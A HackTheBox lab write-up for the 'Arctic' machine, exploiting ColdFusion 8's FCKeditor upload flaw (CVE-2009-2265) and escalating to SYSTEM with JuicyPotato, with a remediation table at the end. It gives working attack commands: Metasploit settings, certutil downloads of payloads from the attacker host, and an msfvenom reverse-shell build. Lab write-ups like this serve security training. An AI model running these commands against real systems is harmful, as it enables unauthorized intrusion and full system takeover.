# Arctic — HackTheBox Writeup

**Platform:** HackTheBox | **Difficulty:** Easy | **Target IP:** 10.129.150.1 | **Attacker IP:** 10.10.15.130

## Machine info

![Machine info](images/01-machine-card.png)

## Summary

**Arctic** is a HackTheBox machine built around an exposed ColdFusion 8 installation whose bundled FCKeditor file manager connector accepts an uploaded file disguised with a null-byte extension bypass, allowing unauthenticated remote code execution and escalating the resulting foothold to SYSTEM by abusing an enabled impersonation privilege.

**Attack chain:** ColdFusion FCKeditor Remote Code Execution → tolis → SeImpersonatePrivilege Abuse via JuicyPotato → SYSTEM

## 1. Reconnaissance

Reconnaissance began with a TCP port scan.

```
nmap -sS -sV -sC -oN scan.txt 10.129.150.1

PORT      STATE SERVICE VERSION
135/tcp   open  msrpc   Microsoft Windows RPC
8500/tcp  open  http    JRun Web Server
|_http-title: Index of /
49154/tcp open  msrpc   Microsoft Windows RPC
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows
```

The scan found `JRun Web Server` on port 8500, the servlet engine used by Adobe `ColdFusion`, with directory listing enabled on the web root.

![Directory listing](images/02-directory-listing-root.png)

The `CFIDE` folder exposed the administrator interface and several other `ColdFusion` components.

![CFIDE directory listing](images/03-cfide-directory-listing.png)

Browsing to `/CFIDE/administrator/` reached the `ColdFusion 8` Administrator login page, confirming a version vulnerable to unauthenticated remote code execution through its bundled `FCKeditor` connector, `CVE-2009-2265`.

![ColdFusion 8 Administrator login](images/04-coldfusion-admin-login.png)

## 2. Remote Code Execution via ColdFusion FCKeditor

The equivalent Metasploit module was configured against the target:

```
msf exploit(windows/http/coldfusion_fckeditor) > use exploit/windows/http/coldfusion_fckeditor
msf exploit(windows/http/coldfusion_fckeditor) > set rhosts 10.129.150.1
msf exploit(windows/http/coldfusion_fckeditor) > set rport 8500
msf exploit(windows/http/coldfusion_fckeditor) > set lhost 10.10.15.130
```

Running the exploit uploaded a Java reverse shell disguised as a `.jsp` file through the vulnerable connector and returned a command shell:

![FCKeditor RCE shell](images/05-fckeditor-rce-shell.png)

The user target file was read from the desktop of `tolis`.

![user flag](images/06-user-flag.png)

## 3. Privilege Escalation via JuicyPotato

A privilege check on the current session showed `SeImpersonatePrivilege` enabled, a condition abusable with the Potato family of local privilege escalation tools.

```
C:\Users\tolis\Desktop>whoami /priv

PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                               State
============================= ========================================= ========
SeChangeNotifyPrivilege       Bypass traverse checking                  Enabled
SeImpersonatePrivilege        Impersonate a client after authentication Enabled
SeCreateGlobalPrivilege       Create global objects                     Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set            Disabled
```

Given the target's Windows Server 2008 R2 build, `6.1.7600`, `JuicyPotato` was selected and transferred to the desktop of `tolis` via `certutil`.

```
C:\Users\tolis\Desktop>certutil -split -urlcache -f http://10.10.15.130:8000/JuicyPotato.exe

****  Online  ****
  000000  ...
  054e00
CertUtil: -URLCache command completed successfully.
```

A Windows executable reverse shell was generated with `msfvenom` to pair with `JuicyPotato`.

```
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=10.10.15.130 LPORT=5555 -f exe -o shell.exe

Payload size: 509 bytes
Final size of exe file: 7680 bytes
Saved as: shell.exe
```

The payload was transferred to the target the same way as `JuicyPotato.exe`.

```
C:\Users\tolis\Desktop>certutil -urlcache -f http://10.10.15.130:8000/shell.exe shell.exe

****  Online  ****
CertUtil: -URLCache command completed successfully.
```

With a Metasploit `multi/handler` listening for `windows/x64/meterpreter/reverse_tcp`, `JuicyPotato` was executed pointing to the payload, using the `BITS` CLSID:

```
C:\Users\tolis\Desktop>JuicyPotato.exe -l 1337 -p c:\users\tolis\desktop\shell.exe -t * -c {4991d34b-80a1-4291-83b6-3328366b9097}

Testing {4991d34b-80a1-4291-83b6-3328366b9097} 1337
....
[+] authresult 0
{4991d34b-80a1-4291-83b6-3328366b9097};NT AUTHORITY\SYSTEM

[+] CreateProcessWithTokenW OK
```

The handler caught the resulting connection.

![JuicyPotato SYSTEM shell](images/07-juicypotato-system-shell.png)

SYSTEM privileges were confirmed directly:

```
meterpreter > getuid
Server username: NT AUTHORITY\SYSTEM
```

A native shell was opened from the session:

```
meterpreter > shell
Process 3012 created.
Channel 1 created.
Microsoft Windows [Version 6.1.7600]
Copyright (c) 2009 Microsoft Corporation.  All rights reserved.

C:\Windows\system32>
```

The system target file was read from the desktop of `Administrator`.

![root flag](images/08-root-flag.png)

## Root Cause & Remediation

| Issue | Fix |
|---|---|
| `ColdFusion 8`'s bundled `FCKeditor` connector allowed unauthenticated file uploads through a null-byte extension bypass, `CVE-2009-2265`, enabling remote code execution | Upgrade `ColdFusion` to a patched version or remove the `FCKeditor` connector entirely |
| `SeImpersonatePrivilege` was enabled for a low-privileged account, letting a local user abuse COM/DCOM impersonation to obtain a SYSTEM token | Apply vendor mitigations for impersonation-privilege abuse and restrict `SeImpersonatePrivilege` to accounts that strictly require it |
